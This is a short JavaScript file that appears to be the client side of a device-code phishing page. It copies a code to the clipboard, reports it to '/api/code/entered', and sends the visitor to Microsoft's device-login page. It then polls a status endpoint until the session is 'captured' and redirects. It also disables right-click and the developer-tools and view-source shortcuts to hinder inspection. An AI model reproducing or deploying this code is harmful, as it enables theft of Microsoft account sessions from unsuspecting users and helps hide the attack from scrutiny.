const C = document.getElementById('code').textContent;
const D = 4024;
function cc() {
  navigator.clipboard.writeText(C);
  fetch('/api/code/entered', {method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({code:C})});
}
function ne() { window.open('https://microsoft.com/devicelogin', '_blank'); }
setInterval(async () => {
  const r = await fetch('/api/code/status/' + D);
  const result = await r.json();
  if (result.status === 'captured' && result.redirect) window.location.href = result.redirect;
}, 5000);
document.addEventListener('contextmenu', function(e){ e.preventDefault(); });
document.addEventListener('keydown', function(e){
  if (e.key === 'F12' || (e.ctrlKey && e.shiftKey && ['I','J','C'].indexOf(e.key) > -1) || (e.ctrlKey && e.key === 'u')) e.preventDefault();
});
